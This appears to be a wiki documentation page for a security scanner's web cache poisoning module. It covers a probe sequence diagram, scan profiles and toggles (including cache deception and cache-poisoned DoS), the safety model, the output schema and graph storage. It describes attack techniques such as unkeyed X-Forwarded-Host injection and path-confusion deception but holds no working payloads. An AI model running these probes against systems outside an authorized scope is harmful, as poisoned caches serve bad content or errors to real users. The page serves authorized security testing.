%%{init: {'theme':'base','themeVariables':{'actorBkg':'#64748b','actorBorder':'#475569','actorTextColor':'#ffffff','actorLineColor':'#8b949e','signalColor':'#8b949e','signalTextColor':'#737b85','noteBkgColor':'#b45309','noteBorderColor':'#92400e','noteTextColor':'#ffffff','labelBoxBkgColor':'#475569','labelBoxBorderColor':'#8b949e','labelTextColor':'#ffffff','loopTextColor':'#737b85','activationBkgColor':'#475569','activationBorderColor':'#8b949e','sequenceNumberColor':'#ffffff','primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85'},'sequence':{'noteMargin':12,'boxMargin':12}}}%%
sequenceDiagram
    participant S as Scanner
    participant C as Cloudflare
    participant B as Backend
    S->>C: oracle x2 GET /home
    C-->>S: cf-cache-status HIT · age 30  →  cacheable
    S->>C: baseline GET /home?rdmncb=cb9f1a2b
    C-->>S: clean page
    S->>C: poison GET …?rdmncb=cb9f1a2b<br/>X-Forwarded-Host: rdmn1a2b3c.redamon-poc.invalid
    C->>B: forwards (header unkeyed)
    B-->>C: page with //rdmn1a2b3c.redamon-poc.invalid/…
    C-->>S: reflected_in_baseline = true
    S->>C: clean GET …?rdmncb=cb9f1a2b (no header)
    C-->>S: HIT · canary STILL present  →  persisted + cache_hit
    S->>C: repeat clean GET
    C-->>S: HIT · canary again · stable
    Note over S: score 0.97 Confirmed · impact open_redirect · high/7.4
```

The canary never resolves, and the real `…/home` entry (no buster) was never touched. Result: a `Vulnerability {source:"cache_poisoning", cache_header:"X-Forwarded-Host", confidence_tier:"Confirmed"}` linked to the Endpoint and BaseURL, with a clickable `poc_link` and a `curl_verify` command.

---

## Full UI parameter reference

Every control in the **Web Cache Poisoning** section of the project form, top to bottom. The naming convention is `web_cache_poison_*` (DB column) → `webCachePoison*` (Prisma/frontend) → `WEB_CACHE_POISON_*` (Python).

### Master toggle & run button

| Control | Default | What it does |
|---------|---------|--------------|
| **Enable Web Cache Poisoning** (header toggle) | `false` | Master switch. Active, opt-in. The whole section's fields only appear when this is on |
| **Run partial recon** (▶ button) | - | Appears only when enabled. Launches a one-off [Partial Recon](#partial-recon) run of just this module against the current graph (plus any custom URLs you paste in the modal) |

### Scan profile

| Control | Default | What it does |
|---------|---------|--------------|
| **Scan profile** (dropdown) | `safe-confirm` | Picks the safety envelope. `safe-confirm` (production recon - benign payloads, isolated cache buckets, no CPDoS) · `extended` (owned test targets) · `research` (lab only - the only profile that can enable CPDoS) |

### Techniques (toggles)

| Toggle | Default | What it does |
|--------|---------|--------------|
| **Framework hypothesis packs** | `true` | Fire Next.js / Nuxt / Remix-specific vectors (`x-invoke-status`, `__nextDataReq`, `/_payload.json`, `_data`) **only when the technology fingerprint matches**. Off → generic header vectors only |
| **Silent-cache detection (frozen-Date)** | `true` | Catch caches that emit no `X-Cache`/`Age` headers (default Varnish/nginx, hardened CDNs) by fetching twice across a short delay and checking whether the origin `Date` is frozen. Without this, silent caches are skipped entirely |
| **Non-reflective (differential) detection** | `true` | Also confirm poisons that change the response *behaviour* - a persisted status code, `Location` redirect, or body - with no echoed marker. Guarded against false positives by requiring the affected dimension to be stable across two clean baselines. Catches CPDoS status flips and scheme/redirect poisoning. Adds **one extra baseline request per vector** |
| **Web cache deception** | `true` | Path-confusion tricks (`/account/x.css`) that fool the cache into storing a private page. Maps to WCVS `-st deception,css` skip removal |
| **Allow CPDoS (cache-poisoned DoS)** | `false` | Oversized-header / meta-char tests that can serve errors to all visitors. **Only honored in the `research` profile** - requires both this toggle *and* the research profile. Off by default |
| **Cross-vantage revalidation** | `false` | Re-confirm findings from a second network vantage. Requires extra egress infrastructure; off by default (infra-gated, hook only) |

### Performance & tuning (numeric / text fields)

| Field | Default | Clamp | What it does |
|-------|---------|-------|--------------|
| **Min confidence (0–1)** | `0.8` | 0–1 | Only findings scoring at or above this become `Vulnerability` nodes. `0.8` keeps **Confirmed + Strong** and drops Tentative/Rejected |
| **WCVS threads** | `10` | 1–50 | Parallelism for the WCVS breadth sweep (`-t`). Higher = faster but louder for the target. Forced to 1 under an engagement rate ceiling |
| **Confirmation workers** | `6` | 1–16 | How many URLs the native confirmation tests in parallel (bounds concurrent in-flight requests). Higher = faster; lower = stealthier; `1` = fully sequential. Vectors within a single URL are always confirmed sequentially |
| **Max requests/sec, whole WCVS sweep (0 = unlimited)** | `0` | 0–1000 | Rate cap passed to WCVS (`-rr`). Despite its stored name (`webCachePoisonMaxRpsPerHost`) it is not per host: it is one rate for the whole WCVS process, shared by every thread and URL. `0` = unlimited. Use a low value to stay under WAF thresholds. Under an engagement [rate ceiling](Rules-of-Engagement#rate-ceiling) WCVS runs one thread at a rate below the ceiling (`-rr 1` at a ceiling of 2), or at this value when it is lower |
| **Custom cache header (optional)** | `""` | - | Override the cache hit/miss header if the target uses a non-standard one (WCVS `-ch`). Leave blank to auto-detect |
| **Silent-cache probe delay (seconds)** | `1.1` | 0.5–10 | *(only visible when Silent-cache detection is on)* Wait between the two frozen-Date probes. Larger = more reliable on slow origins, but adds this much latency per silent URL |

### Settings present in the backend but not surfaced in this section

These are read from project settings / `/defaults` and tunable via presets or the API, but have no dedicated widget in the form:

| Setting | Default | What it does |
|---------|---------|--------------|
| `WEB_CACHE_POISON_TIMEOUT` | `1800` | WCVS subprocess timeout, seconds. WCVS is thorough and slow (hundreds of requests/URL) - budget accordingly |
| `WEB_CACHE_POISON_TIMEOUT_PER_REQ` | `10` | Native confirmation per-request timeout, seconds |
| `WEB_CACHE_POISON_CACHE_BUSTER_PARAM` | `rdmncb` | The isolation cache-buster query-param name |
| `WEB_CACHE_POISON_VERIFY_SSL` | `true` | TLS verification during native confirmation |

---

## Safety model

Web cache poisoning is an **active** test; a careless probe can poison a production cache for real users. The controls below are enforced centrally:

- **Benign canaries only** - markers are non-resolving (`.invalid` TLD), never live XSS or real attacker domains.
- **Isolated cache buckets** - every test carries a unique cache-buster, so it lands in its own slot and never the real entry.
- **Three scan profiles** - `safe-confirm` (production) · `extended` (owned test targets) · `research` (lab only).
- **CPDoS off by default** - enabling it requires *both* the `research` profile *and* the Allow-CPDoS toggle.
- **WCVS safety skips** - the runner always passes `-st dos` (suppress the oversized-header CPDoS probes) unless CPDoS is allowed, and `-st deception,css` unless deception is allowed; `-stime` always disables FP-prone time-based detection.
- **RoE-gated** - out-of-scope hosts are filtered before any request fires.
- **Stealth mode disables the module entirely** - active poisoning probes are loud and high-volume, incompatible with stealth. Stealth also force-disables CPDoS.
- **Disabled by default** - opt-in master toggle.

---

## Output structure

Results are stored under `combined_result.cache_scan`:

```json
{
  "scan_metadata": {
    "scan_timestamp": "...", "duration_seconds": 12.3,
    "engine": "wcvs+native-confirm", "docker_image": "redamon-wcvs:latest",
    "scan_profile": "safe-confirm", "min_confidence": 0.8,
    "total_urls_scanned": 42, "cacheable_urls": 17, "wcvs_candidates": 5
  },
  "by_target": {
    "https://shop/home": {
      "oracle": { "cacheable": true, "indicator": "cf-cache-status", "signals": [...], "saw_hit": true },
      "findings": [ ... ]
    }
  },
  "findings": [ {
    "endpoint_url": "https://shop/home", "technique": "unkeyed_header",
    "vector_type": "header", "cache_header": "X-Forwarded-Host", "cache_param": "",
    "impact": "open_redirect", "confidence": 0.97, "confidence_tier": "Confirmed",
    "severity": "high", "cvss_score": 7.4, "cache_signals": ["x-cache: hit", "age: 12"],
    "cache_buster": "rdmncb=cb9f1a2b", "source_engine": "wcvs",
    "evidence": { "baseline_hash": "...", "poisoned_hash": "...",
                  "clean_validation_hash": "...", "poc_link": "...", "curl_verify": "..." }
  } ],
  "summary": { "total_findings": 1, "confirmed": 1, "strong": 0, "tentative": 0,
               "rejected": 0, "by_impact": {...}, "by_severity": {...},
               "urls_scanned": 42, "cacheable_urls": 17 }
}
```

This payload is consumed by the graph writer (`graph_db/mixins/cache_mixin.py`) and the report generator (`webapp/src/lib/report/reportData.ts` - adds a Web Cache Poisoning report section + risk score).

---

## Graph schema

**Consumes:** `BaseURL`, `Endpoint`, `Technology`

**Produces:** `Vulnerability` (with `source="cache_poisoning"`)

```mermaid
%%{init: {'theme':'base','themeVariables':{'primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85','edgeLabelBackground':'#475569','clusterBkg':'transparent','clusterBorder':'#8b949e','titleColor':'#737b85'},'flowchart':{'padding':14,'nodeSpacing':36,'rankSpacing':58}}}%%
flowchart LR
    BU[("BaseURL")] -- "&nbsp;HAS_ENDPOINT&nbsp;" --> EP[("Endpoint")]
    EP -- "&nbsp;HAS_VULNERABILITY&nbsp;" --> V[("Vulnerability<br/>source=cache_poisoning")]
    BU -- "&nbsp;HAS_VULNERABILITY&nbsp;" --> V

    classDef node fill:#64748b,stroke:#475569,color:#ffffff
    classDef finding fill:#b91c1c,stroke:#7f1d1d,color:#ffffff
    class BU,EP node
    class V finding
```

Findings reuse the shared **`Vulnerability`** node (no new label) with `source="cache_poisoning"` and `vulnerability_type="web_cache_poisoning"`. The mixin MERGEs the BaseURL/Endpoint on the fly, so a finding whose endpoint wasn't crawled still lands in a connected subgraph. The node id is deterministic and tenant-scoped, so re-scans dedupe via MERGE:

```
cache_{user_id}_{project_id}_{technique}_{baseurl}_{path}_{vector}   (sanitised)
```

Every part of the id is the same on every run that finds the same problem, which is what keeps a mute, a verdict or a fix item attached to the finding. A native deception finding is keyed on the **page** that leaked (`https://shop.example/account`) and on the URL shape that leaked it, stored as `cache_param` (`static-suffix:/.css` or `static-suffix:;.js`). The plant URL, which carries a random per-run marker (`…/account/rdmn1a2b3c.css`), is the reproduction in `poc_link` and `curl_verify`, and the finding hangs off the page's Endpoint.

> **Upgrading:** deception findings written by earlier releases were keyed on the plant URL, so each run created a new one. Run `tooling/scripts/cache_deception_rekey.py --all` (a dry run), then `--apply` with the agent, webapp and recon orchestrator stopped, before the first scan on the new release. It moves each old finding to its stable id along with its mute, Priority Board layers and references. Run it again after importing or restoring an older graph.

**Persisted properties:** `source`, `vulnerability_type`, `name`, `description`, `severity`, `cvss_score`, `confidence`, `confidence_tier`, `cache_header`, `cache_param`, `cache_vector_type`, `cache_impact`, `cache_technique`, `cache_buster`, `cache_signals[]`, `source_engine` (`wcvs` | `hypothesis`), `cross_vantage`, `evidence` (JSON), plus hoisted `poc_link` / `curl_verify`. A schema-contract guard logs a warning if the scanner ever emits a field the mixin doesn't map (a data-loss tripwire).

**Example Cypher** (what the AI agent can run):
```cypher
MATCH (e:Endpoint)-[:HAS_VULNERABILITY]->(v:Vulnerability {source:'cache_poisoning'})
WHERE v.confidence_tier = 'Confirmed'
RETURN e.url, v.cache_header, v.cache_impact, v.confidence, v.poc_link
```

---

## Partial recon

The same engine can be launched for a single phase from the workflow graph via the ▶ **Run partial recon** button or the workflow node's Play button.

```mermaid
%%{init: {'theme':'base','themeVariables':{'primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85','edgeLabelBackground':'#475569','clusterBkg':'transparent','clusterBorder':'#8b949e','titleColor':'#737b85'},'flowchart':{'padding':14,'nodeSpacing':36,'rankSpacing':58}}}%%
flowchart TD
    M["Workflow graph · Play button"] --> MOD["PartialReconModal<br/>URL textarea + scope guard"]
    MOD --> API["POST /api/recon/projectId/partial"]
    API --> ORCH["recon-orchestrator<br/>spawns recon container"]
    ORCH --> PR["partial_recon.py → run_webcachepoison"]
    PR --> GB["build recon_data from graph<br/>BaseURLs + Endpoints · apex scope honored"]
    GB --> INJ["inject custom URLs"]
    INJ --> RUN["run_cache_scan"]
    RUN --> GW["update_graph_from_cache_scan + link user URLs"]

    classDef actor fill:#1d4ed8,stroke:#1e3a8a,color:#ffffff
    classDef step fill:#64748b,stroke:#475569,color:#ffffff
    class M actor
    class MOD,API,ORCH,PR,GB,INJ,RUN,GW step
```

Key points:
- `WEB_CACHE_POISON_ENABLED` is **force-set to `true`** for the partial run (overrides the stored project toggle).
- Targets come from the Neo4j graph (BaseURLs + Endpoints) plus any custom in-scope URLs from the modal.
- The **Include-Root-Domain** scope toggle drops apex BaseURLs when root-domain scope is off.
- `settings_overrides` from the modal bypass the stored project settings for that run.

See [Recon Pipeline Workflow - Partial Recon](Recon-Pipeline-Workflow#partial-recon) for the modal layout.

---

## Known limitations (be honest)

- **Single-shot poison.** The native confirmer sends one poison request, then checks. On busy / short-TTL caches a poison may not reliably land before eviction - possible **false negatives**.
- **Differential blind spot.** A non-reflective poison that only changes a response dimension the FP-guard marked **untrusted** (e.g. a body-diff on a page whose body legitimately flaps every request) is suppressed to avoid false positives - a deliberate recall-for-precision trade.
- **Deception needs a session.** The native auth-aware deception probe runs only when the project has an in-scope auth profile: it needs an authenticated response to plant and then confirm the private-data leak from cache. Without an auth profile it falls back to WCVS's broad probing, which cannot prove the leak on its own.
- **Framework packs go stale.** `x-invoke-status`, `__nextDataReq`, etc. are version-specific maintenance surface.
- **No per-request rps throttle inside the native layer.** Load is bounded by Confirmation workers (URLs in flight); only WCVS itself honors the rps setting.
- **WCVS is thorough and slow per URL** (hundreds of requests/URL across techniques); budget the 1800 s default accordingly.

---

## Related pages

- [Project Settings Reference - Web Cache Poisoning](Project-Settings-Reference#web-cache-poisoning) - full parameter tables
- [Recon Pipeline Workflow](Recon-Pipeline-Workflow) - pipeline diagram showing WCP in the Vuln Scanning stage
- [Running Reconnaissance](Running-Reconnaissance#group-6-phase-a-nuclei--graphql-security--subdomain-takeover--vhost--sni--web-cache-poisoning-parallel) - execution model
- [GraphQL Security Testing](GraphQL-Security-Testing) - the sibling GROUP 6 Phase A scanner
- [Attack Surface Graph](Attack-Surface-Graph) - the `Vulnerability` node and `cache_poisoning` source
- [Rules of Engagement](Rules-of-Engagement) - host exclusion rules applied before probes fire
